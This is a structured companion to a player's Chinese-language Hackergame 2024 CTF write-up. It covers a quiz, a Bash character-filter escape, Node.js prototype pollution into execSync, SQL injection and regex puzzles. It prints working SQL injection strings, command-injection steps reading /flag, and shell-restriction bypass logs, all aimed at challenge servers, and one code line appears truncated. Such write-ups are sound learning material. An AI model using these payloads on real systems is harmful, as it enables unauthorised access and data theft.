# HackerGame 2024 Writeup

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-E9AE4323CAF4AA2A`
> Repository: USTC-Hackergame/hackergame2024-writeups
> Original path: players/sxzz/README.md
> Source: https://github.com/USTC-Hackergame/hackergame2024-writeups/blob/deb6fa3f906e2d0e905f5de5b12757d89f54f812/players/sxzz/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `sql_injection`
**Platform:** Unknown
**Difficulty:** 

## Description

这几天沉迷 Hackergame 2024，现在终于结束了！ 🥳 我得了 39 名 / 2460 人（🔝1.5%）。 涉及的编程语言有：Python、C（当然，CTF 题目就是 C 和 python 的天下）、JavaScript、Bash、SQL、Rust。 文章略长，请善用 📖 TOC 目录。~~（或直接跳到总结）~~

## Concept

这几天沉迷 Hackergame 2024，现在终于结束了！ 🥳 我得了 39 名 / 2460 人（🔝1.5%）。 涉及的编程语言有：Python、C（当然，CTF 题目就是 C 和 python 的天下）、JavaScript、Bash、SQL、Rust。 文章略长，请善用 📖 TOC 目录。~~（或直接跳到总结）~~

## Objective

Reproduce the documented solution for HackerGame 2024 Writeup and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- 猫咪问答（Hackergame 十周年纪念版）
- 比大小王
- 不宽的宽字符
- PowerfulShell

## Tools

netcat, python, file, docker

## Phases

### analysis: 猫咪问答（Hackergame 十周年纪念版）

这题其实完全是考互联网冲浪中的信息搜集了。 1. 在 Hackergame 2015 比赛开始前一天晚上开展的赛前讲座是在哪个教室举行的？ 经过了漫长的 Google 搜索，发现了 LUG 有个网站，记录了很多活动的细节。我们可以在侧边栏看到「信息安全大赛」的页面（也就是 Hackergame）。在活动记录看到了往届的信息，2017 是第四届，倒推一下 2015 也就是第二届。我们也就跳转到了答案页面。 [!NOTE] 3A204 2. 众所周知，Hackergame 共约 25 道题目。近五年（不含今年）举办的 Hackergame 中，题目数量最接近这个数字的那一届比赛里有多少人注册参加？ 首先我们要知道 2019 ~ 2023 年比赛的题目数量。毫无技巧，纯数数。去往届的 writeup 数题目个数，算一下哪个最接近 25。然后会发现怎么没有 2019 的呢！？ 继续去互联网信息搜集（俗称 Google），找到了。但为什么就不能放到一个 GitHub org 呢？（难道有什么隐情 🫢） 通过计算发现 2019 年的最接近（写 writeup 的现在已经不想一个一个算了）。 然后去

```js
import { AutoTokenizer } from '@huggingface/transformers'

const content = await fetch('http://{target_ip}:13030/', {
  headers: {
    Cookie: 'session=your-session',
  },
}).then((r) => r.text())

const tokenizer = await AutoTokenizer.from_pretrained(
  'meta-llama/Meta-Llama-3-70B',
)
const res = tokenizer.encode(content)
console.log(res.length)
```

### analysis: 比大小王

我第二个做的题目，我的主场是 Web。 直接分析页面源码。发现它会把数据状态存在一个全局变量 state 中。我们直接机算出所有 state.values。然后等倒数完成后，调用 submit 函数提交。

```js
submit(state.values.map(([a, b]) => (a ')))
```

### analysis: 不宽的宽字符

我是 C/C++ 语言半吊子，所以靠的是 ChatGPT 打辅助告诉我代码都是什么意思 🤡。 因为这个环境还要用到 Linux x86 + Wine 来模拟在 Windows 上的环境。M1 chip + macOS 真的好难跑起来，遂开了个~~阿里云~~（广告位招租）的云电脑，下了个 Clion 跑起来了。现在环境已经扬了，所以只能靠我的记忆来回忆一下。 以我的知识大概知道：Windows 用的是坑爹的 UTF-16，每个字符占 2~3 个字节。但是普通的 char 只有一个字节。 我们再把 (char*)filename.c_str() 打印出来会发现，它会把一个 ASCII 字符拆成两个字节。那我们只需要构造一个字符串，使得每个字拆开正好是 Z:\theflag 的 ASCII 字节。 得到「㩚瑜敨汦条」，但我们需要用 \0 来截断后面添加的 you_cant_get_the_flag。所以我们可以随便找个以 00 结尾的四位数字符，比如说 '\u5000'。我们就可以得到答案「㩚瑜敨汦条倀」。 <REDACTED_FLAG>

```js
const str = 'Z:\\theflag'
const arr = [...str]
let s = ''
for (let i = 0; i < arr.length; i += 2) {
  s += String.fromCharCode(
    parseInt(
      '0x' +
        arr[i + 1].charCodeAt(0).toString(16) +
        arr[i].charCodeAt(0).toString(16),
    ),
  )
}

console.log(s)
```

### exploitation: PowerfulShell

我们首先看看还剩下什么字符可以用，把键盘上看到的字符都打出来，然后删掉不能用的。我们得到以下字符 然后去看 Bash 教程，把能用的语法都记一记。 https://wangdoc.com/bash/expansion#%E6%B3%A2%E6%B5%AA%E7%BA%BF%E6%89%A9%E5%B1%95 ~: HOME 目录 ~+ 当前目录（其实和 HOME 目录一样的） https://wangdoc.com/bash/string#%E5%AD%90%E5%AD%97%E7%AC%A6%E4%B8%B2 ${varname:offset:length}：提取子串，但需要注意的是：只能使用 varname，而不是表达式。因此我们需要把表达式的值存下来。 不能使用字母，那我们如何起一个变量名呢？_123456789 是可用的，也是合法的 varname。 这题我特意把做题的日志存下来了，直接看日志吧。

Documented artifact:
`, [], {}, _, -, $, 1-9, :, =, +, ~

### exploitation: PowerfulShell (command 2)

我们首先看看还剩下什么字符可以用，把键盘上看到的字符都打出来，然后删掉不能用的。我们得到以下字符 然后去看 Bash 教程，把能用的语法都记一记。 https://wangdoc.com/bash/expansion#%E6%B3%A2%E6%B5%AA%E7%BA%BF%E6%89%A9%E5%B1%95 ~: HOME 目录 ~+ 当前目录（其实和 HOME 目录一样的） https://wangdoc.com/bash/string#%E5%AD%90%E5%AD%97%E7%AC%A6%E4%B8%B2 ${varname:offset:length}：提取子串，但需要注意的是：只能使用 varname，而不是表达式。因此我们需要把表达式的值存下来。 不能使用字母，那我们如何起一个变量名呢？_123456789 是可用的，也是合法的 varname。 这题我特意把做题的日志存下来了，直接看日志吧。

```bash
PowerfulShell@hackergame> _1=~+                        // _1=/players
PowerfulShell@hackergame> _2=${_1:2:1}                 // _2=l
PowerfulShell@hackergame> _3=${_1:7:1}                 // _3=s
PowerfulShell@hackergame> $_2$_3                       // ls
PowerfulShell.sh
PowerfulShell@hackergame> _4=$[1-1]                    // _4=0
PowerfulShell@hackergame> $_2$_3 ${_1:_4:1}            // ls /
bin
boot
dev
etc
flag
home
lib
lib32
lib64
libx32
media
mnt
opt
players
proc
root
run
sbin
srv
sys
tmp
usr
var

PowerfulShell@hackergame> _5=`$_2$_3 ${_1:_4:1}`       // _5=`ls /` (也就是刚刚的结果)
PowerfulShell@hackergame> _6=${_5:15:1}                // _6=c
PowerfulShell@hackergame> _7=${_5:19:1}                // _7=a
PowerfulShell@hackergame> _8=${_5:7:1}                 // _8=t
PowerfulShell@hackergame> $_6$_7$_8 ${_1:_4:1}${_5:17} // cat /
<REDACTED_FLAG>
cat: home: No such file or directory
cat: lib: No such file or directory
cat: lib32: No such file or directory
cat: lib64: No such file or directory
cat: libx32: No such file or directory
cat: media: No such file or directory
cat: mnt: No such file or directory
cat: opt: No such file or directory
cat: players: No such file or directory
cat: proc: No such file or directory
cat: root: No such file or directory
cat: run: No such file or directory
cat: sbin: No such file or directory
cat: srv: No such file or directory
cat: sys: No such file or directory
cat: tmp: No such file or directory
cat: usr: No such file or directory
cat: var: No such file or directory
PowerfulShell@hackergame>
```

### analysis: 后记

其实可以简单点，~+ 就是 ~；我们可以直接用 bash 执行任意命令，比 cat / 更强大了。 所以，我又做了一遍。 <REDACTED_FLAG>

```bash
PowerfulShell@hackergame> _1=~
PowerfulShell@hackergame> _2=${_1:2:1}
PowerfulShell@hackergame> _3=${_1:7:1}
PowerfulShell@hackergame> _4=`$_2$_3 ${_1:1-1:1}`
PowerfulShell@hackergame> _5=${_4:1-1:1}
PowerfulShell@hackergame> _6=${_4:19:1}
PowerfulShell@hackergame> _7=${_4:71-1:1}
PowerfulShell@hackergame> _8=${_4:22:1}
PowerfulShell@hackergame> $_5$_6$_7$_8
cat /flag
<REDACTED_FLAG>
```

### analysis: Node.js is Web Scale

Web，熟悉的味道。 打开题目，我花了好久才注意到，最下面有个 View source code 的链接 🌚。好吧，我们来看看代码怎么写的。 在 /execute 路由可以看到，它用了 execSync。那么这里应该就是突破口了。尤其是它的注释写了 obviously safe 来挑衅，只能是这里了。 不过它执行的是 cmds 对象中预设好的命令，有什么办法我们可以增加新的命令吗？尤其我们可以看到 /set 路由，它帮我们处理好了深层属性的设置。噢，原型链攻击！ 通过上面的代码，可以注入一个 evil 的属性到任意的对象中。所以我们只需要设置一次 key: proto.evil, value: ls /。然后访问 /execute?cmd=evil，不难发现有个 flag 文件。把 value 改为 cat /flag，再访问一遍就拿到 flag 了。 <REDACTED_FLAG>

```js
const a = {}
a.__proto__.evil = 996
a.evil // 996
```

### analysis: 窥视未知

先把题目下载下来，我们直接锁定 main.py 的 67 行！ 很显然，我们可以注入 SQL 语句。试试 /view?conversation_id=' or 1=1 --，果然没问题。我们再看看源码，首页只显示 shown = true 的记录，所以我们看看 shown = false 的记录。访问 /view?conversation_id=' or shown=false --，拿到第二题的 flag！ 等等，怎么又是第二题的先做完 🤪！ <REDACTED_FLAG> （有 &amp; 记得要替换成 &）

```python
results = execute_query(f"select title, contents from messages where id = '{conversation_id}'")
```

### analysis: 千里挑一

那第一题怎么办？不知道，先把所有数据导出来看看再说！但 python 只把第一条数据取来了，我们可以通过 union select 构建出一个子查询，加上 group_concat 把所有内容合并成一条数据，一起导出来！ 拿到内容可以发现，除了刚刚的 flag，还有一条 flag 藏在众多的内容中。 <REDACTED_FLAG>

Documented artifact:
' union select title, group_concat(contents, ' ') as contents from messages --

### analysis: Easy

通过 ChatGPT 可知，我们只需要关注最后四位数。 要在不使用四则运算和任何转换的情况下计算十进制数对 16 取模（即 mod 16），我们可以利用十进制数的性质来简化计算。具体来说，我们只需要关注十进制数的最后四位。这是因为 16 是 2 的 4 次方，所以一个十进制数的最后四位就足以确定其对 16 取模的结果。 所以只需要穷举出所有 4 位数，然后找到 16 的倍数即可。 把这个正则丢到题目环境里，就可以得出 flag。这题有了 GPT 的加持，不算难。 <REDACTED_FLAG>

```js
const arr = new Array(10000)
  .fill(0)
  .map((v, i) => i)
  .filter((v) => v % 16 === 0)
const grouped = Object.groupBy(arr, (v) => String(v).length)

let regex = '(0|1|2|3|4|5|6|7|8|9)*('
regex += grouped[2].map((v) => '00' + v).join('|')
regex += '|'
regex += grouped[3].map((v) => '0' + v).join('|')
regex += '|'
regex += grouped[4].join('|')
regex += ')'

console.log(regex)
```

### analysis: Medium

通过 Google 搜了下，发现了有人问过类似的问题，不过倍数是 3，我们是 13。 再链接到了另一个问题，倍数是 7。有人的回答中提到了 DFA（确定有限状态自动机）。也就是说我们可以用 DFA 来解决这个问题。接下来就要请出 ChatGPT 了。 prompt: 帮我构建一个状态机：L = {w | w is a binary representation of an integer divisible by 13 } GPT 帮我生成了一个表格来表示状态机。 然后我找到了 greenery 包，可以用来生成正则表达式。（不过要用旧版本的 v3 才行） 生成的正则表达式包含 ?，我们需要把它替换成 *；把 {n} 展开，例如 1{2} 替换成 11。 <REDACTED_FLAG>

```python
from greenery import fsm, lego

dfa = fsm.fsm(
    alphabet={"0", "1"},
    states={0, 1, 2, 3, 4, 5, 6, 7, 8, 9, 10, 11, 12},
    initial=0,
    finals={0},
    map={
        0: {"0": 0, "1": 1},
        1: {"0": 2, "1": 3},
        2: {"0": 4, "1": 5},
        3: {"0": 6, "1": 7},
        4: {"0": 8, "1": 9},
        5: {"0": 10, "1": 11},
        6: {"0": 12, "1": 0},
        7: {"0": 1, "1": 2},
        8: {"0": 3, "1": 4},
        9: {"0": 5, "1": 6},
        10: {"0": 7, "1": 8},
        11: {"0": 9, "1": 10},
        12: {"0": 11, "1": 12},
    },
)
print(lego.from_fsm(dfa))
```

### analysis: Alice

我们让 Alice 端成为 TCP server。Alice 会先打开文件，然后等待 Bob 连接。 当连接进来后，Alice 会先读取文件的内容，然后发送给 Bob。同时也会接收 Bob 发来的数据，然后写入到刚刚读取的文件的位置。

```rust
// Alice
use std::{
    fs::OpenOptions,
    io::{Read, Write},
    net::TcpListener,
    os::unix::fs::FileExt,
};

fn main() -> std::io::Result {
    let file = OpenOptions::new()
        .read(true)
        .write(true)
        .truncate(false)
        .open("/space/file")?;

    // start tcp server
    let listener = TcpListener::bind("127.0.0.1:8000")?;

    let mut tcp_stream = listener.incoming().next().unwrap()?;
    println!("Connection established: {:?}", tcp_stream);

    const BUFFER_SIZE: usize = 1024;
    let tcp_buf = &mut [0u8; BUFFER_SIZE];
    let file_buf = &mut [0u8; BUFFER_SIZE];
    let mut offset = 0;

    while file.read_exact_at(tcp_buf, offset).is_ok() {
        // read file
        file.read_exact_at(file_buf, offset).unwrap();
        tcp_stream.write_all(file_buf).unwrap();

        // write file
        tcp_stream.read_exact(file_buf).unwrap();
        file.write_all_at(file_buf, offset).unwrap();

        offset += BUFFER_SIZE as u64;
    }

    Ok(())
}
```

## Source

- Repository: `USTC-Hackergame/hackergame2024-writeups`
- Path: `players/sxzz/README.md`
- Commit: `deb6fa3f906e2d0e905f5de5b12757d89f54f812`
- URL: https://github.com/USTC-Hackergame/hackergame2024-writeups/blob/deb6fa3f906e2d0e905f5de5b12757d89f54f812/players/sxzz/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
